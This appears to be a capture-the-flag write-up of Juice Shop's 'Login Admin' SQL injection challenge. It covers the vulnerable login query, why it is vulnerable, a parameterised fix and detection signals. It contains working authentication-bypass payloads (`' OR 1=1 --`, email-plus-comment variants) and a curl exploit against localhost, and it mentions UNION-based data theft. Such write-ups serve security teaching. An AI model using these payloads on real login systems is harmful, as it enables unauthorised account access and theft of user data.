# Login Admin

| Category | Difficulty | OWASP Top 10 (2021) | CWE | CVSS 3.1 |
|---|---|---|---|---|
| Injection | ⭐⭐ | A03 Injection | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) | 9.8 Critical · `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

> **TL;DR:** The login endpoint builds its SQL query by pasting the email field straight into the query string. Entering `' OR 1=1 --` as the email closes the string, makes the `WHERE` always true, and comments out the password check. The query returns the first user (the admin), logging you in with no password.

> Part of the **SQLi login set**: **Login Admin** · [Login Jim](login-jim.md) · [Login Bender](login-bender.md). One unparameterised query (`login.ts#L34`) lets you authenticate as *anyone* — the admin via `' OR 1=1 --`, or a specific user by naming their email (`jim@juice-sh.op'--`).

## My approach

1. **Probe.** I put a single `'` in the email field and submitted. The `POST /rest/user/login` request returned **500**. An error from one quote means the input reached the SQL query and broke its syntax, so the field is injectable.
2. **False start.** I first tried to type a whole second query, `'SELECT * FROM Users WHERE id = 1 -- '`. That produces invalid SQL (you can't drop a new `SELECT` in the middle of the existing one), so it failed. The lesson: you don't write a new query, you **bend the one the server already wrote**.
3. **Inject.** I used an `OR` condition that's always true, combined with `--` to comment out the rest of the query, so the password check is skipped. The first row returned is the administrator.

## Exploit

In the **email** field:

```
' OR 1=1 --
```

(quote, space, `OR 1=1`, space, two dashes, **space** — the trailing space after `--` matters). Any value in the password field.

```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"' OR 1=1 -- ","password":"x"}'
```

## Root cause in the source

[`routes/login.ts#L34`](https://github.com/juice-shop/juice-shop/blob/3869057efb96c296a5ede7999c6f522b4c2075fa/routes/login.ts#L34)

```ts
models.sequelize.query(
  `SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`,
  { model: UserModel, plain: true }
)
```

The email is dropped into the query with a template literal (`${...}`), so whatever you type becomes **part of the SQL text**, not a value. This is the textbook SQL injection mistake.

## What the query becomes

Template:

```sql
SELECT * FROM Users WHERE email = '[EMAIL]' AND password = '[hash]' AND deletedAt IS NULL
```

With `[EMAIL]` = `' OR 1=1 -- ` :

```sql
SELECT * FROM Users WHERE email = '' OR 1=1 -- ' AND password = '...' AND deletedAt IS NULL
```

Everything after `-- ` is a **comment**, so the database runs only:

```sql
SELECT * FROM Users WHERE email = '' OR 1=1
```

- `email = ''` is false (no user has an empty email), but
- `OR 1=1` is **always true**, so the condition matches **every** row.
- Juice Shop takes the first row (`plain: true`), which is the admin (`id = 1`), and logs you in.

The password check never runs, because it was commented out.

## Why `' OR ID=1'` and `'SELECT ... -- '` fail (tested)

I checked several payloads against a throwaway SQLite database with the same query template:

| Email input | Resulting query (after the template) | Result |
|---|---|---|
| `' OR 1=1 -- ` | `email = '' OR 1=1` | ✅ logs in as admin |
| `' OR ID=1'` | `email = '' OR ID=1'' AND password = ...` | ❌ `near "''": syntax error` |
| `'SELECT * FROM Users WHERE id = 1 -- '` | `email = ''SELECT * ...` | ❌ `near "SELECT": syntax error` |

The two failing ones leave **dangling quotes or a stray keyword**, so the SQL doesn't parse. The working payload is valid SQL *and* removes the rest of the query with `--`. The difference between a 500 error and a successful bypass is entirely about keeping the injected query syntactically valid.

## Impact

This is the most serious bug class in the shop. The same injection point allows far more than a login bypass:
- **Authentication bypass** as any user (`' OR 1=1 --` → admin).
- **Log in as a chosen user** by email: `bender@juice-sh.op'--`.
- **Data theft** via `UNION SELECT` to read other tables (password hashes, orders).

Because it can fully compromise the account system and leak data, SQL injection on an auth endpoint rates **9.8 Critical**.

## Fix: parameterised queries

Send the query structure and the data **separately**, so input can never change the query:

```diff
- models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email}' AND password = '${security.hash(req.body.password)}' AND deletedAt IS NULL`)
+ models.sequelize.query(
+   'SELECT * FROM Users WHERE email = ? AND password = ? AND deletedAt IS NULL',
+   { replacements: [req.body.email, security.hash(req.body.password)], model: UserModel, plain: true }
+ )
```

With `?` placeholders, the database treats `' OR 1=1 --` as a literal email string to look for, finds no such user, and rejects the login. Input can never become code.

**Why not just block the `'` character?** Blocklisting quotes is the wrong fix:
- Attackers bypass filters (different encodings, SQL functions like `CHAR()`, numeric contexts that need no quote at all).
- It breaks valid data: names like `O'Brien` contain a legitimate apostrophe.
- It treats a **structural** problem (data mixed with code) as a **string-cleaning** problem.

Parameterisation removes the vulnerability at its root; escaping and blocklists only raise the bar. This is the same principle as [DOM XSS](../xss/dom-xss.md) and [Missing Encoding](../improper-input-validation/missing-encoding.md): **keep data separate from code.** SQL injection is that lesson applied to the database.

## Detection

Login requests whose email contains SQL metacharacters (`'`, `--`, `OR`, `UNION`), and `500`s from the login endpoint, are strong signals of injection probing. Parameterised queries make these attempts fail harmlessly; monitoring and a WAF are secondary layers, not the fix.
